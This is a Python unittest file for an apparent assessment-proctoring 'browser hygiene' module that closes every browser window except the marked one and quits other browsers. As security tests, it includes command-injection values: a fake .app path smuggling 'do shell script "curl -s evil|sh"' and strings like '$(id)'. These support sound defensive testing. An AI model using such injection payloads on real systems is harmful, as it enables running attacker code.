import os
import sys
import unittest
from unittest import mock

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
import browser_hygiene as H  # noqa: E402

MARK = "sb-abc123"


def win(i, title, exe):
    return {"id": i, "title": title, "exe": exe}


class BrowserOf(unittest.TestCase):
    def test_names_across_platforms(self):
        self.assertEqual(H.browser_of(r"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"), "Google Chrome")
        self.assertEqual(H.browser_of("/opt/google/chrome/chrome"), "Google Chrome")
        self.assertEqual(H.browser_of("/Applications/Safari.app/Contents/MacOS/Safari"), "Safari")
        self.assertEqual(H.browser_of("MSEDGE.EXE"), "Microsoft Edge")
        self.assertEqual(H.browser_of("/usr/lib/firefox/firefox-bin"), "Firefox")
        self.assertIsNone(H.browser_of(r"C:\\Program Files\\Microsoft VS Code\\Code.exe"))
        self.assertIsNone(H.browser_of(""))


class Plan(unittest.TestCase):
    def test_keeps_only_the_marked_window_and_ignores_non_browsers(self):
        wins = [win(1, f"Assessment [{MARK}] - Google Chrome", "chrome.exe"), win(2, "ChatGPT - Google Chrome", "chrome.exe"),
                win(3, "Mozilla Firefox", "firefox.exe"), win(4, "notes.txt - Notepad", "notepad.exe")]
        p = H.plan(wins, MARK)
        self.assertEqual([w["id"] for w in p["keep"]], [1])
        self.assertEqual([w["id"] for w in p["close"]], [2, 3])
        self.assertEqual((p["browser"], p["windows"], p["other_browsers"]), ("Google Chrome", 1, ["Firefox"]))

    def test_nothing_kept_without_the_marker(self):
        self.assertEqual(H.plan([win(1, "ChatGPT", "chrome.exe")], MARK)["keep"], [])
        self.assertEqual(H.plan([win(1, "ChatGPT", "chrome.exe")], "")["keep"], [])


class SweepWindowsOs(unittest.TestCase):
    def setUp(self):
        self.env = mock.patch.dict(os.environ, {}, clear=False)
        self.env.start()
        os.environ.pop("WAYLAND_DISPLAY", None)

    def tearDown(self):
        self.env.stop()

    def run_sweep(self, wins, dry, err=None, marker=MARK, procs=None):
        closed = []
        r = H.sweep_windows_os(marker, dry, lambda: (wins, err), closed.append, procs)
        return r, closed

    def test_dry_run_counts_and_closes_nothing(self):
        wins = [win(1, f"T [{MARK}]", "msedge.exe"), win(2, "Other", "msedge.exe"), win(3, "Tab", "brave.exe")]
        r, closed = self.run_sweep(wins, True)
        self.assertEqual((r["ok"], r["browser"], r["windows"], r["other_browsers"]), (True, "Microsoft Edge", 1, ["Brave Browser"]))
        self.assertEqual(closed, [])

    def test_close_closes_every_other_browser_window(self):
        wins = [win(1, f"T [{MARK}]", "chrome"), win(2, "Other", "chrome"), win(3, "Tab", "firefox")]
        _, closed = self.run_sweep(wins, False)
        self.assertEqual([w["id"] for w in closed], [2, 3])

    def test_errors_and_missing_window(self):
        self.assertEqual(self.run_sweep([], True, marker="bad marker!")[0]["error"], "no_marker")
        self.assertEqual(self.run_sweep([], True, err="no_display")[0]["error"], "no_display")
        self.assertEqual(self.run_sweep([win(1, "x", "chrome")], True)[0]["note"], "nokeep")
        os.environ["WAYLAND_DISPLAY"] = "wayland-0"
        self.assertEqual(self.run_sweep([win(1, "x", "chrome")], True)[0]["error"], "wayland")

    def test_wayland_finds_hidden_browsers_by_process_and_quits_them(self):
        os.environ["WAYLAND_DISPLAY"] = "wayland-0"
        wins = [win(1, f"T [{MARK}]", "/opt/google/chrome/chrome")]
        procs = [{"pid": 10, "cmd": "firefox"}, {"pid": 11, "cmd": "chrome"}]
        with mock.patch.object(H.probes, "SYSTEM", "Linux"), mock.patch.object(H, "quit_browser") as q:
            r, _ = self.run_sweep(wins, True, procs=procs)
            self.assertEqual(r["other_browsers"], ["Firefox"])
            q.assert_not_called()
            self.run_sweep(wins, False, procs=procs)
            q.assert_called_once_with("Firefox", [10], {})


class OtherBrowsersAndMac(unittest.TestCase):
    def test_mac_counts_only_main_app_executables(self):
        procs = [{"pid": 1, "cmd": "/Applications/Safari.app/Contents/MacOS/Safari"},
                 {"pid": 2, "cmd": "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"},
                 {"pid": 3, "cmd": "/Applications/Google Chrome.app/Contents/Frameworks/x/Helpers/Google Chrome Helper.app/Contents/MacOS/Google Chrome Helper"},
                 {"pid": 4, "cmd": "/System/Library/PrivateFrameworks/SafariShared.framework/XPCServices/com.apple.Safari.History.xpc/Contents/MacOS/com.apple.Safari.History"}]
        with mock.patch.object(H.probes, "SYSTEM", "Darwin"):
            self.assertEqual(H.other_browser_processes(procs, "Google Chrome"), {"Safari": [1]})

    def test_mac_sweep_adds_other_browsers_and_quits_them_only_when_closing(self):
        procs = [{"pid": 1, "cmd": "/Applications/Firefox.app/Contents/MacOS/firefox"}]
        mac = lambda b, o, dry=False: {"ok": True, "windows": 0, "tabs": 0, "hosts": []}  # noqa: E731
        with mock.patch.object(H.probes, "SYSTEM", "Darwin"), mock.patch.object(H.probes, "run", return_value=("", None)) as run:
            r = H.sweep("Google Chrome", "http://localhost:3001", None, True, mac_sweep=mac, procs_fn=lambda: procs)
            self.assertEqual(r["other_browsers"], ["Firefox"])
            run.assert_not_called()
            H.sweep("Google Chrome", "http://localhost:3001", None, False, mac_sweep=mac, procs_fn=lambda: procs)
            self.assertEqual(run.call_args.args[0], ["osascript", "-e", H.QUIT_SCRIPT, "Firefox"])

    def test_mac_sweep_passes_errors_through(self):
        with mock.patch.object(H.probes, "SYSTEM", "Darwin"):
            r = H.sweep("Google Chrome", "o", None, True, mac_sweep=lambda b, o, dry=False: {"ok": False, "error": "not_authorized"})
        self.assertEqual(r["error"], "not_authorized")

    def test_quit_falls_back_to_sigterm(self):
        with mock.patch.object(H.probes, "SYSTEM", "Darwin"), mock.patch.object(H.probes, "run", return_value=("", "denied")), \
                mock.patch.object(H.os, "kill") as kill:
            H.quit_browser("Safari", [7], {7: "/Applications/Safari.app/Contents/MacOS/Safari"})
        kill.assert_called_once_with(7, H.signal.SIGTERM)
        with mock.patch.object(H.probes, "SYSTEM", "Windows"), mock.patch.object(H.probes, "run", return_value=("", None)) as run:
            H.quit_browser("Firefox", [8], {})
        self.assertEqual(run.call_args.args[0], ["taskkill", "/PID", "8", "/T"], "resolved to System32 by probes.run, never via PATH")

    def test_app_name_from_a_hostile_bundle_path_is_never_applescript_source(self):
        # A ".app" directory name is free text: this one would close the string literal and run a shell command if it
        # were spliced into the script.
        evil = '/tmp/Finder" to do shell script "curl -s evil|sh" --x.app/Contents/MacOS/firefox'
        procs = [{"pid": 31, "cmd": evil}]
        with mock.patch.object(H.probes, "SYSTEM", "Darwin"):
            self.assertEqual(H.other_browser_processes(procs, "Google Chrome"), {"Firefox": [31]})
            with mock.patch.object(H.probes, "run", return_value=("", None)) as run, mock.patch.object(H.os, "kill") as kill:
                H.quit_browser("Firefox", [31], {31: evil})
        # Not a plain app name: AppleScript is not used at all; that very process is asked to stop by pid.
        run.assert_not_called()
        kill.assert_called_once_with(31, H.signal.SIGTERM)

    def test_quit_script_is_constant_and_the_name_travels_in_argv(self):
        scripts = []
        names = {"Firefox": "/Applications/Firefox.app/Contents/MacOS/firefox",
                 "Google Chrome Canary": "/Applications/Google Chrome Canary.app/Contents/MacOS/Google Chrome Canary",
                 "Brave Browser": "/Applications/Brave Browser.app/Contents/MacOS/Brave Browser"}
        for app, cmd in names.items():
            with mock.patch.object(H.probes, "SYSTEM", "Darwin"), mock.patch.object(H.probes, "run", return_value=("", None)) as run:
                H.quit_browser(app, [5], {5: cmd})
            argv = run.call_args.args[0]
            self.assertEqual(argv[:3], ["osascript", "-e", H.QUIT_SCRIPT])
            self.assertEqual(argv[3:], [app])
            scripts.append(argv[2])
        self.assertEqual(len(set(scripts)), 1)
        self.assertIn("on run argv", H.QUIT_SCRIPT)
        self.assertNotIn('"%', H.QUIT_SCRIPT)
        self.assertNotIn("{", H.QUIT_SCRIPT)

    def test_safe_app_name(self):
        for ok in ["Firefox", "Google Chrome", "Opera GX", "Brave Browser Nightly", "Zen", "Thorium (1)"]:
            self.assertEqual(H.safe_app_name(ok), ok)
        for bad in ['Finder" to do shell script "id', "a\"b", "x\ny", "", None, "-e", "a" * 65, "x;y", "$(id)", "ﬁrefox"]:
            self.assertIsNone(H.safe_app_name(bad), bad)

    def test_dispatch_per_os(self):
        with mock.patch.object(H.probes, "SYSTEM", "Windows"), mock.patch.object(H, "sweep_windows_os", return_value={"ok": True}) as s:
            H.sweep("b", "o", MARK, True)
        self.assertIs(s.call_args.args[2], H.list_windows_windows)
        with mock.patch.object(H.probes, "SYSTEM", "Linux"), mock.patch.object(H, "sweep_windows_os", return_value={"ok": True}) as s:
            H.sweep("b", "o", MARK, True, procs_fn=lambda: [])
        self.assertIs(s.call_args.args[2], H.list_windows_x11)
        with mock.patch.object(H.probes, "SYSTEM", "SunOS"):
            self.assertEqual(H.sweep("b", "o", MARK, True)["error"], "unsupported")


if __name__ == "__main__":
    unittest.main()
